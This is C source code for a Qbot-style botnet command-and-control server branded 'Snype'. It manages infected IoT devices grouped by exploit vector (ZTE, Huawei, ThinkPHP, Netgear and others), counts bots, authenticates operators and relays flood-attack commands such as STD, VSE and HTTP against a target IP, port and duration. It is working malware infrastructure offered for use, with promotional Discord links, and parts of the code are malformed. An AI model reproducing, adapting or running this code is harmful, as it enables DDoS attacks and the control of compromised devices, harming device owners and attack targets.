#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <inttypes.h>
#include <string.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>
#include <unistd.h>
#include <time.h>
#include <fcntl.h>
#include <sys/epoll.h>
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <arpa/inet.h>
#define MAXFDS 1000000
// SOURCE BY BABA AND RYAN
// SOURCE BY RYAN AND BABA                                                                                                                        
struct login_info {
	char username[100];
	char password[100];
};
static struct login_info accounts[100];
struct clientdata_t {
	    uint32_t ip;
		char zte;
		char jaws;
		char ssh;
		char huawei;
		char thinkphp;
		char yarn;
		char webmin;
		char dreambox;
		char netis;
		char netgear;
		char linksys;
		char server;
		char unk;
	char connected;
} clients[MAXFDS];
struct telnetdata_t {
    int connected;
} managements[MAXFDS];
struct args {
    int sock;
    struct sockaddr_in cli_addr;
};

static volatile FILE *telFD;
static volatile FILE *fileFD;
static volatile int epollFD = 0;
static volatile int listenFD = 0;
static volatile int OperatorsConnected = 0;
static volatile int TELFound = 0;
static volatile int scannerreport;
static volatile int DUPESDELETED = 0;

int fdgets(unsigned char *buffer, int bufferSize, int fd) {
	int total = 0, got = 1;
	while(got == 1 && total < bufferSize && *(buffer + total - 1) != '\n') { got = read(fd, buffer + total, 1); total++; }
	return got;
}
void trim(char *str) {
	int i;
    int begin = 0;
    int end = strlen(str) - 1;
    while (isspace(str[begin])) begin++;
    while ((end >= begin) && isspace(str[end])) end--;
    for (i = begin; i <= end; i++) str[i - begin] = str[i];
    str[i - begin] = '\0';
}
static int make_socket_non_blocking (int sfd) {
	int flags, s;
	flags = fcntl (sfd, F_GETFL, 0);
	if (flags == -1) {
		perror ("fcntl");
		return -1;
	}
	flags |= O_NONBLOCK;
	s = fcntl (sfd, F_SETFL, flags);
    if (s == -1) {
		perror ("fcntl");
		return -1;
	}
	return 0;
}
static int create_and_bind (char *port) {
	struct addrinfo hints;
	struct addrinfo *result, *rp;
	int s, sfd;
	memset (&hints, 0, sizeof (struct addrinfo));
	hints.ai_family = AF_UNSPEC;
	hints.ai_socktype = SOCK_STREAM;
    hints.ai_flags = AI_PASSIVE;
    s = getaddrinfo (NULL, port, &hints, &result);
    if (s != 0) {
		fprintf (stderr, "getaddrinfo: %s\n", gai_strerror (s));
		return -1;
	}
	for (rp = result; rp != NULL; rp = rp->ai_next) {
		sfd = socket (rp->ai_family, rp->ai_socktype, rp->ai_protocol);
		if (sfd == -1) continue;
		int yes = 1;
		if ( setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &yes, sizeof(int)) == -1 ) perror("setsockopt");
		s = bind (sfd, rp->ai_addr, rp->ai_addrlen);
		if (s == 0) {
			break;
		}
		close (sfd);
	}
	if (rp == NULL) {
		fprintf (stderr, "Could not bind\n");
		return -1;
	}
	freeaddrinfo (result);
	return sfd;
}
void broadcast(char *msg, int us, char *sender)
{
        int sendMGM = 1;
        if(strcmp(msg, "PING") == 0) sendMGM = 0;
        char *wot = malloc(strlen(msg) + 10);
        memset(wot, 0, strlen(msg) + 10);
        strcpy(wot, msg);
        trim(wot);
        time_t rawtime;
        struct tm * timeinfo;
        time(&rawtime);
        timeinfo = localtime(&rawtime);
        char *timestamp = asctime(timeinfo);
        trim(timestamp);
        int i;
        for(i = 0; i < MAXFDS; i++)
        {
                if(i == us || (!clients[i].connected)) continue;
                if(sendMGM && managements[i].connected)
                {
                        send(i, "\x1b[1;34m", 9, MSG_NOSIGNAL);
                        send(i, sender, strlen(sender), MSG_NOSIGNAL);
                        send(i, ": ", 2, MSG_NOSIGNAL); 
                }
                send(i, msg, strlen(msg), MSG_NOSIGNAL);
                send(i, "\n", 1, MSG_NOSIGNAL);
        }
        free(wot);
}
void *BotEventLoop(void *useless)
{
	struct epoll_event event;
	struct epoll_event *events;
	int s;
	events = calloc(MAXFDS, sizeof event);
	while (1)
	{
		int n, i;
		n = epoll_wait(epollFD, events, MAXFDS, -1);
		for (i = 0; i < n; i++)
		{
			if ((events[i].events & EPOLLERR) || (events[i].events & EPOLLHUP) || (!(events[i].events & EPOLLIN)))
			{
				clients[events[i].data.fd].connected = 0;
                clients[events[i].data.fd].zte = 0;
                clients[events[i].data.fd].jaws = 0;
                clients[events[i].data.fd].ssh = 0;
                clients[events[i].data.fd].huawei = 0;
                clients[events[i].data.fd].thinkphp = 0;
                clients[events[i].data.fd].yarn = 0;
                clients[events[i].data.fd].webmin = 0;
                clients[events[i].data.fd].dreambox = 0;
                clients[events[i].data.fd].netis = 0;
                clients[events[i].data.fd].netgear = 0;
                clients[events[i].data.fd].linksys = 0;
                clients[events[i].data.fd].server = 0;
                clients[events[i].data.fd].unk = 0;
				close(events[i].data.fd);
				continue;
			}
			else if (listenFD == events[i].data.fd)
			{
				while (1)
				{
					struct sockaddr in_addr;
					socklen_t in_len;
					int infd, ipIndex;

					in_len = sizeof in_addr;
					infd = accept(listenFD, &in_addr, &in_len);
					if (infd == -1)
					{
						if ((errno == EAGAIN) || (errno == EWOULDBLOCK)) break;
						else
						{
							perror("accept");
							break;
						}
					}

					clients[infd].ip = ((struct sockaddr_in *)&in_addr)->sin_addr.s_addr;

					int dup = 0;
					for (ipIndex = 0; ipIndex < MAXFDS; ipIndex++)
					{
						if (!clients[ipIndex].connected || ipIndex == infd) continue;

						if (clients[ipIndex].ip == clients[infd].ip)
						{
							dup = 1;
							break;
						}
					}

					if (dup)
					{
						DUPESDELETED++;
						continue;
					}

					s = make_socket_non_blocking(infd);
					if (s == -1) { close(infd); break; }

					event.data.fd = infd;
					event.events = EPOLLIN | EPOLLET;
					s = epoll_ctl(epollFD, EPOLL_CTL_ADD, infd, &event);
					if (s == -1)
					{
						perror("epoll_ctl");
						close(infd);
						break;
					}

					clients[infd].connected = 1;
					send(infd, "~ SC ON\n", 9, MSG_NOSIGNAL);

				}
				continue;
			}
			else
			{
				int thefd = events[i].data.fd;
				struct clientdata_t *client = &(clients[thefd]);
				int done = 0;
				client->connected = 1;
				client->zte = 0;
				client->jaws = 0;
				client->ssh = 0;
				client->huawei = 0;
				client->thinkphp = 0;
				client->yarn = 0;
				client->webmin = 0;
				client->dreambox = 0;
				client->netis = 0;
				client->netgear = 0;
				client->linksys = 0;
				client->server = 0;
				client->unk = 0;
				while (1)
				{
					ssize_t count;
					char buf[2048];
					memset(buf, 0, sizeof buf);

					while (memset(buf, 0, sizeof buf) && (count = fdgets(buf, sizeof buf, thefd)) > 0)
					{
						if (strstr(buf, "\n") == NULL) { done = 1; break; }
						trim(buf);/*Snype. CNC*/
						if (strcmp(buf, "PING") == 0) {
							if (send(thefd, "PONG\n", 5, MSG_NOSIGNAL) == -1) { done = 1; break; }
							continue;
						}
										        if(strstr(buf, "zte") == buf)
												{
													client->zte = 1;
												}
												if(strstr(buf, "jaws") == buf)
												{
													client->jaws = 1;
												}
												if(strstr(buf, "ssh") == buf)
												{
													client->ssh = 1; 
												}
												if(strstr(buf, "huawei") == buf)
												{
													client->huawei = 1; 
												}
												if(strstr(buf, "thinkphp") == buf)
												{
													client->thinkphp = 1; 
												}
												if(strstr(buf, "yarn") == buf)
												{
													client->yarn = 1; 
												}
												if(strstr(buf, "webmin") == buf)
												{
													client->webmin = 1; 
												}
												if(strstr(buf, "dreambox") == buf)
												{
													client->dreambox = 1;
												}
												if(strstr(buf, "netis") == buf)
												{
													client->netis = 1;
												}					
												if(strstr(buf, "netgear") == buf)
												{
													client->netgear = 1;
												}					
												if(strstr(buf, "linksys") == buf)
												{
													client->linksys = 1;
												}		
												if(strstr(buf, "server") == buf)
												{
													client->server = 1;
												}		
												if(strstr(buf, "unknown") == buf)
												{
													client->unk = 1;
												}													
						if (strcmp(buf, "PONG") == 0) {
							continue;
						}
						printf(" \"%s\"\n", buf);
					}

					if (count == -1)
					{
						if (errno != EAGAIN)
						{
							done = 1;
						}
						break;
					}
					else if (count == 0)
					{
						done = 1;
						break;
					}
				}

				if (done)
				{
					client->connected = 0;
					client->zte = 0;
					client->jaws = 0;
					client->ssh = 0;
					client->huawei = 0;
					client->thinkphp = 0;
					client->yarn = 0;
					client->webmin = 0;
					client->dreambox = 0;
					client->netis = 0;
					client->netgear = 0;
					client->linksys = 0;
					client->server = 0;
					client->unk = 0;
					close(thefd);
				}
			}
		}
	}
}

unsigned int unkConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].unk) continue;
                total++;
        }
 
        return total;
}
unsigned int serverConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].server) continue;
                total++;
        }
 
        return total;
}
unsigned int linksysConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].linksys) continue;
                total++;
        }
 
        return total;
}
unsigned int netgearConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].netgear) continue;
                total++;
        }
 
        return total;
}
unsigned int netisConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].netis) continue;
                total++;
        }
 
        return total;
}
unsigned int dreamboxConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].dreambox) continue;
                total++;
        }
 
        return total;
}
unsigned int webminConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].webmin) continue;
                total++;
        }
 
        return total;
}
unsigned int jawsConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].jaws) continue;
                total++;
        }
 
        return total;
}

unsigned int zteConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].zte) continue;
                total++;
        }
 
        return total;
}


unsigned int sshConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].ssh) continue;
                total++;
        }
 
        return total;
}

unsigned int huaweiConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].huawei) continue;
                total++;
        }
 
        return total;
} 

unsigned int thinkphpConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].thinkphp) continue;
                total++;
        }
 
        return total;
}

unsigned int yarnConnected()
{
        int i = 0, total = 0;
        for(i = 0; i < MAXFDS; i++)
        {
                if(!clients[i].yarn) continue;
                total++;
        }
 
        return total;
}

unsigned int botsconnect()
{
	int i = 0, total = 0;
	for (i = 0; i < MAXFDS; i++)
	{
		if (!clients[i].connected) continue;
		total++;
	}

	return total;
}
int Find_Login(char *str) {
    FILE *fp;
    int line_num = 0;
    int find_result = 0, find_line=0;
    char temp[512];

    if((fp = fopen("User_login.txt", "r")) == NULL){
        return(-1);
    }
    while(fgets(temp, 512, fp) != NULL){
        if((strstr(temp, str)) != NULL){
            find_result++;
            find_line = line_num;
        }
        line_num++;
    }
    if(fp)
        fclose(fp);
    if(find_result == 0)return 0;
    return find_line;
}

void *BotWorker(void *sock) {
	int datafd = (int)sock;
	int find_line;
	OperatorsConnected++;
    pthread_t title;
    char buf[2048];
	char* username;
	char* password;
	memset(buf, 0, sizeof buf);
	char botnet[2048];
	memset(botnet, 0, 2048);
	char botcount [2048];
	memset(botcount, 0, 2048);
	char statuscount [2048];
	memset(statuscount, 0, 2048);

	FILE *fp;
	int i=0;
	int c;
	fp=fopen("User_login.txt", "r");
	while(!feof(fp)) {
		c=fgetc(fp);
		++i;
	}
    int j=0;
    rewind(fp);
    while(j!=i-1) {
		fscanf(fp, "%s %s", accounts[j].username, accounts[j].password);
		++j;
	}	
		char clearscreen [2048];
		memset(clearscreen, 0, 2048);
		sprintf(clearscreen, "\033[1A");
		char user [5000];	
		
        sprintf(user, "\e[0mUsername\e[38;5;134m:\e[0m\e[30m: ");
		
		if(send(datafd, user, strlen(user), MSG_NOSIGNAL) == -1) goto end;
        if(fdgets(buf, sizeof buf, datafd) < 1) goto end;
        trim(buf);
		char* nickstring;
		sprintf(accounts[find_line].username, buf);
        nickstring = ("%s", buf);
        find_line = Find_Login(nickstring);
        if(strcmp(nickstring, accounts[find_line].username) == 0){
        if(send(datafd, clearscreen,   		strlen(clearscreen), MSG_NOSIGNAL) == -1) goto end;
		char password [5000];
        sprintf(password, "\e[0mPassword\e[38;5;134m:\e[0m\e[30m: ", accounts[find_line].username);
		if(send(datafd, password, strlen(password), MSG_NOSIGNAL) == -1) goto end;
        if(fdgets(buf, sizeof buf, datafd) < 1) goto end;

        trim(buf);
        if(strcmp(buf, accounts[find_line].password) != 0) goto failed;
        memset(buf, 0, 2048);
		
        goto Banner;
        }
void *TitleWriter(void *sock) {
	int datafd = (int)sock;
    char string[2048];
    while(1) {
		memset(string, 0, 2048);
        sprintf(string, "%c]0; IoT: %d  %c", '\033', botsconnect(), '\007');
        if(send(datafd, string, strlen(string), MSG_NOSIGNAL) == -1) return;
		sleep(2);
		}
}		
        failed:
		if(send(datafd, "\033[1A", 5, MSG_NOSIGNAL) == -1) goto end;
        goto end;

		Banner:
		pthread_create(&title, NULL, &TitleWriter, sock);
		        char clearscreennieogga  [800];
		        char banner1  [800];

				sprintf(clearscreennieogga,  "\033[2J\033[1;1H\r\n");     
				sprintf(banner1,  "\e[0mHello \e[38;5;134m%s,\e[0m welcome to \e[4;38;5;134mSnype\e[0m. Enjoy your stay.\e[0m\r\n", accounts[find_line].username);
 
				if(send(datafd, clearscreennieogga,  strlen(clearscreennieogga),	MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, banner1,  strlen(banner1),	MSG_NOSIGNAL) == -1) goto end;
		while(1) {
		char input [5000];
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
		break;
		}
		pthread_create(&title, NULL, &TitleWriter, sock);
        managements[datafd].connected = 1;

		while(fdgets(buf, sizeof buf, datafd) > 0) {   

      if(strstr(buf, "help") || strstr(buf, "HELP") || strstr(buf, "?") || strstr(buf, "helpme") || strstr(buf, "Help")) {
				pthread_create(&title, NULL, &TitleWriter, sock);
				char hel1  [800];
				char hel2  [800];
				char hel3  [800];
				char hel4  [800];
				char hel5  [800];
                sprintf(hel1,  "\e[38;5;134m[\e[0mi\e[38;5;134m]══════════════════════════════[\e[0mi\e[38;5;134m] \e[0m\r\n");    
				sprintf(hel2,  "\e[38;5;134m ║ \e[0mBOTS    \e[1;34m| \e[0mbots connected      \e[0m \e[38;5;134m║   \e[0m\r\n");              
				sprintf(hel3,  "\e[38;5;134m ║ \e[0mMETHODS \e[1;34m| \e[0mall methods bot has \e[0m \e[38;5;134m║ \e[0m\r\n");
				sprintf(hel4,  "\e[38;5;134m ║ \e[0mCLEAR   \e[1;34m| \e[0msimple clears screen\e[0m \e[38;5;134m║ \e[0m\r\n");    
                sprintf(hel5,  "\e[38;5;134m[\e[0mi\e[38;5;134m]══════════════════════════════[\e[0mi\e[38;5;134m] \e[0m\r\n");    
                
				if(send(datafd, hel1,  strlen(hel1),  MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, hel2,  strlen(hel2),  MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, hel3,  strlen(hel3),  MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, hel4,  strlen(hel4),  MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, hel5,  strlen(hel5),  MSG_NOSIGNAL) == -1) goto end;
				pthread_create(&title, NULL, &TitleWriter, sock);
		char input [5000];
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
				continue;
 		}
			if (strstr(buf, "bots") || strstr(buf, "BOTS") || strstr(buf, "botcount") || strstr(buf, "BOTCOUNT") || strstr(buf, "count") || strstr(buf, "COUNT")) {
            char synpur1[128];
            char synpur2[128];
            char synpur3[128];
            char synpur4[128];
            char synpur5[128];
            char synpur6[128];
            char synpur7[128];
            char synpur8[128];
            char synpur9[128];
            char synpur0[128];
            char synpurr[128];
            char synpurp[128];
            char synpurq[128];
            char synpurc[128];

            if(serverConnected() != 0)
            {
                sprintf(synpurq,"\e[0mSERVER: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",     serverConnected());
                if(send(datafd, synpurq, strlen(synpurq), MSG_NOSIGNAL) == -1) goto end;
            }
            if(linksysConnected() != 0)
            {
                sprintf(synpur1,"\e[0mLINKSYS: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",     linksysConnected());
                if(send(datafd, synpur1, strlen(synpur1), MSG_NOSIGNAL) == -1) goto end;/*Snype. CNC*/
            }
            if(netgearConnected() != 0)
            {
                sprintf(synpur2, "\e[0mNETGEAR: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",   netgearConnected());
                if(send(datafd, synpur2, strlen(synpur2), MSG_NOSIGNAL) == -1) goto end;
            }
            if(netisConnected() != 0)
            {
                sprintf(synpur3,"\e[0mNETIS: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",   netisConnected());
                if(send(datafd, synpur3, strlen(synpur3), MSG_NOSIGNAL) == -1) goto end;
            }
             if(dreamboxConnected() != 0)
            {
                sprintf(synpur4, "\e[0mDREAMBOX: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",     dreamboxConnected());
               if(send(datafd, synpur4, strlen(synpur4), MSG_NOSIGNAL) == -1) goto end;
            }
             if(webminConnected() != 0)
            {
               sprintf(synpur5, "\e[0mWEBMIN: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",     webminConnected());
               if(send(datafd, synpur5, strlen(synpur5), MSG_NOSIGNAL) == -1) goto end;
            }
             if(jawsConnected() != 0)
            {
               sprintf(synpur6, "\e[0mJAWS: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",     jawsConnected());
               if(send(datafd, synpur6, strlen(synpur6), MSG_NOSIGNAL) == -1) goto end;
            }
             if(zteConnected() != 0)
            {
               sprintf(synpur7,"\e[0mZTE: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[38;5;134m] \e[0m\r\n",     zteConnected());
               if(send(datafd, synpur7, strlen(synpur7), MSG_NOSIGNAL) == -1) goto end;
            }
             if(sshConnected() != 0)
            {
               sprintf(synpur8, "\e[0mSSH: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[0m\e[38;5;134m] \e[0m\r\n",   sshConnected());
               if(send(datafd, synpur8, strlen(synpur8), MSG_NOSIGNAL) == -1) goto end;
            }
             if(thinkphpConnected() != 0)
            {
               sprintf(synpur9,"\e[0mHUAWEI: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[0m\e[38;5;134m] \e[0m\r\n",   huaweiConnected());
               if(send(datafd, synpur9, strlen(synpur9), MSG_NOSIGNAL) == -1) goto end;
            }
             if(zteConnected() != 0)
            {
                sprintf(synpur0, "\e[0mTHINKPHP: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[0m\e[38;5;134m] \e[0m\r\n",     thinkphpConnected());
               if(send(datafd, synpur0, strlen(synpur0), MSG_NOSIGNAL) == -1) goto end;
            }
             if(yarnConnected() != 0)
            {
               sprintf(synpurr, "\e[0mYARN: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[0m\e[38;5;134m] \e[0m\r\n",     yarnConnected());
                if(send(datafd, synpurr, strlen(synpurr), MSG_NOSIGNAL) == -1) goto end;/*Snype. CNC*/
            }
             if(unkConnected() != 0)
            {
               sprintf(synpurc, "\e[0mUNKNOW: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[0m\e[38;5;134m] \e[0m\r\n",     unkConnected());
                if(send(datafd, synpurc, strlen(synpurc), MSG_NOSIGNAL) == -1) goto end;/*Snype. CNC*/
            }
               sprintf(synpurp, "\e[0mTOTAL: \e[0m\e[38;5;134m[\e[0m\e[0m%d\e[0m\e[38;5;134m] \e[0m\r\n",  botsconnect());
               if(send(datafd, synpurp, strlen(synpurp), MSG_NOSIGNAL) == -1) goto end;
            
			pthread_create(&title, NULL, &TitleWriter, sock);
		char input [5000];/*Snype. CNC*/
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
				continue;
			}
				if(strstr(buf, "method") || strstr(buf, "Method") ||  strstr(buf, "ATTACK") || strstr(buf, "Attack") || strstr(buf, "attack") || strstr(buf, "METHOD")) {
				pthread_create(&title, NULL, &TitleWriter, sock);
				char atck1  [800];
				char atck2  [800];
				char atck3  [800];
				char atck4  [800];
			    char atckr  [800];
				char atckb  [800];
				
                sprintf(atckr,  "\e[0m\e[38;5;134m[\e[0mi\e[38;5;134m]══════════════════════════════════════════════════[\e[0mi\e[38;5;134m]\e[0m\r\n");  
				sprintf(atck1,  "\e[0m\e[38;5;134m ║ \e[0m!* XTD IP PORT TIME            \e[1;34m| \e[0mstd custom       \e[0m\e[38;5;134m ║  \e[0m\r\n");
				sprintf(atck2,  "\e[0m\e[38;5;134m ║ \e[0m!* XSE IP PORT TIME 32 1024 10 \e[1;34m| \e[0mvse custom       \e[0m\e[38;5;134m ║  \e[0m\r\n"); 
				sprintf(atck3,  "\e[0m\e[38;5;134m ║ \e[0m!* SVH IP PORT TIME 1024       \e[1;34m| \e[0mstd custom       \e[0m\e[38;5;134m ║  \e[0m\r\n");  
				sprintf(atck4,  "\e[0m\e[38;5;134m ║ \e[0m!* PATCH IP PORT TIME 1024     \e[1;34m| \e[0mcustom http patch\e[0m\e[38;5;134m ║  \e[0m\r\n");  
                sprintf(atckb,  "\e[0m\e[38;5;134m[\e[0mi\e[38;5;134m]══════════════════════════════════════════════════[\e[0mi\e[38;5;134m]\e[0m\r\n");  

                if(send(datafd, atckr,  strlen(atckr),	MSG_NOSIGNAL) == -1) goto end;               
				if(send(datafd, atck1,  strlen(atck1),	MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, atck2,  strlen(atck2),	MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, atck3,  strlen(atck3),	MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, atck4,  strlen(atck4),	MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, atckb,  strlen(atckb),	MSG_NOSIGNAL) == -1) goto end;

				pthread_create(&title, NULL, &TitleWriter, sock);
		char input [5000];
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
				continue;
 		}
			if(strstr(buf, "!* STOP") || strstr(buf, "!* stop") || strstr(buf, "!* Stop"))
			{
				char killattack [2048];
				memset(killattack, 0, 2048);
				char killattack_msg [2048];
				
				sprintf(killattack, "\e[0m ok.\r\n");
				broadcast(killattack, datafd, "output.");
				if(send(datafd, killattack, strlen(killattack), MSG_NOSIGNAL) == -1) goto end;
				while(1) {
		char input [5000];
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
				break;
				}
				continue;
			}
			if(strstr(buf, "CLEAR") || strstr(buf, "clear") || strstr(buf, "Clear") || strstr(buf, "cls") || strstr(buf, "CLS") || strstr(buf, "Cls")) {
				char clearscreen [2048];
				memset(clearscreen, 0, 2048);
				sprintf(clearscreen, "\033[2J\033[1;1H");
				if(send(datafd, clearscreen,  strlen(clearscreen),	MSG_NOSIGNAL) == -1) goto end;
				if(send(datafd, banner1,  strlen(banner1),	MSG_NOSIGNAL) == -1) goto end;
        while(1) {
		char input [5000];
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
				break;
				}
				continue;
			}
            trim(buf);
		char input [5000];
        sprintf(input, "\e[38;5;134mSnype\e[0m\e[1;34m: \e[0m");
		if(send(datafd, input, strlen(input), MSG_NOSIGNAL) == -1) goto end;
            if(strlen(buf) == 0) continue;
            printf("%s: \"%s\"\n",accounts[find_line].username, buf);

			FILE *LogFile;
            LogFile = fopen("Snype_cnc.log", "a");
			time_t now;
			struct tm *gmt;
			char formatted_gmt [50];
			char lcltime[50];
			now = time(NULL);
			gmt = gmtime(&now);
			strftime ( formatted_gmt, sizeof(formatted_gmt), "%I:%M %p", gmt );
            fprintf(LogFile, "[%s]: %s\n", formatted_gmt, buf);
            fclose(LogFile);
            broadcast(buf, datafd, accounts[find_line].username);
            memset(buf, 0, 2048);
        }

		end:
		managements[datafd].connected = 0;
		close(datafd);
		OperatorsConnected--;
}
void *BotListener(int port) {
	int sockfd, newsockfd;
	socklen_t clilen;/*Snype. CNC*/
    struct sockaddr_in serv_addr, cli_addr;
    sockfd = socket(AF_INET, SOCK_STREAM, 0);
    if (sockfd < 0) perror("ERROR opening socket");
    bzero((char *) &serv_addr, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_addr.s_addr = INADDR_ANY;
    serv_addr.sin_port = htons(port);
    if (bind(sockfd, (struct sockaddr *) &serv_addr,  sizeof(serv_addr)) < 0) perror("ERROR on binding");
    listen(sockfd,5);
    clilen = sizeof(cli_addr);
    while(1) {
		newsockfd = accept(sockfd, (struct sockaddr *) &cli_addr, &clilen);
        if (newsockfd < 0) perror("ERROR on accept");
        pthread_t thread;
        pthread_create( &thread, NULL, &BotWorker, (void *)newsockfd);
}}
int main (int argc, char *argv[], void *sock) {
        signal(SIGPIPE, SIG_IGN);
        int s, threads, port;
        struct epoll_event event;
        if (argc != 4) {
			fprintf (stderr, "Usage: %s [port] [threads] [cnc-port]\n", argv[0]);
			exit (EXIT_FAILURE);
        }


        	printf("\e[38;5;134m          [i]══════════════════════════════[i]        \r\n");
        	printf("\e[38;5;134m           ║ \e[0mWelcome to the Snype Qbot CNC\e[38;5;134m. ║        \r\n");
        	printf("\e[38;5;134m          [i]══════════════════════════════[i]        \r\n");
        	printf("\e[38;5;134m                                                       \r\n");
        	printf("\e[38;5;134m   [i]═════════════════════════════════════════════[i]       \r\n");
        	printf("\e[38;5;134m    ║ \e[0mdiscord \e[1;34mRDM \e[0mhttps://discord.gg/zuTtFwq       \e[0m \e[38;5;134m║  \r\n");
        	printf("\e[38;5;134m    ║ \e[0mdiscord \e[1;34mASE \e[0mhttps://discord.gg/BzK825U       \e[0m \e[38;5;134m║  \r\n");
        	printf("\e[38;5;134m    ║ \e[0myoutube \e[1;34mWYN \e[0mhttps://www.youtube.com/c/snoopyy\e[0m \e[38;5;134m║  \r\n");
        	printf("\e[38;5;134m   [i]═════════════════════════════════════════════[i]                     \r\n");
            printf("\e[38;5;134m                                                           \r\n");
            printf("\e[38;5;134m  [i]════════════════════════════════════════════════[i]           \r\n");
            printf("\e[38;5;134m   ║ \e[0m                 wyn. and Baba                   \e[38;5;134m║  \r\n"); 
            printf("\e[38;5;134m   ║ \e[0m'Todos los ninos en tu pais trabajan en granjas' \e[38;5;134m║  \r\n"); 
            printf("\e[38;5;134m  [i]════════════════════════════════════════════════[i] \x1b[1;31m       \r\n"); 

		port = atoi(argv[3]);
		
        threads = atoi(argv[2]);
        listenFD = create_and_bind (argv[1]);
        if (listenFD == -1) abort ();
        s = make_socket_non_blocking (listenFD);
        if (s == -1) abort ();
        s = listen (listenFD, SOMAXCONN);
        if (s == -1) {
			perror ("listen");
			abort ();
        }
        epollFD = epoll_create1 (0);
        if (epollFD == -1) {
			perror ("epoll_create");
			abort ();
        }
        event.data.fd = listenFD;
        event.events = EPOLLIN | EPOLLET;
        s = epoll_ctl (epollFD, EPOLL_CTL_ADD, listenFD, &event);
        if (s == -1) {
			perror ("epoll_ctl");
			abort ();
        }
        pthread_t thread[threads + 2];
        while(threads--) {
			pthread_create( &thread[threads + 1], NULL, &BotEventLoop, (void *) NULL);
        }
        pthread_create(&thread[0], NULL, &BotListener, port);
        while(1) {
			broadcast("PING", -1, "ZERO");
			sleep(60);
        }
        close (listenFD);
        return EXIT_SUCCESS;
}
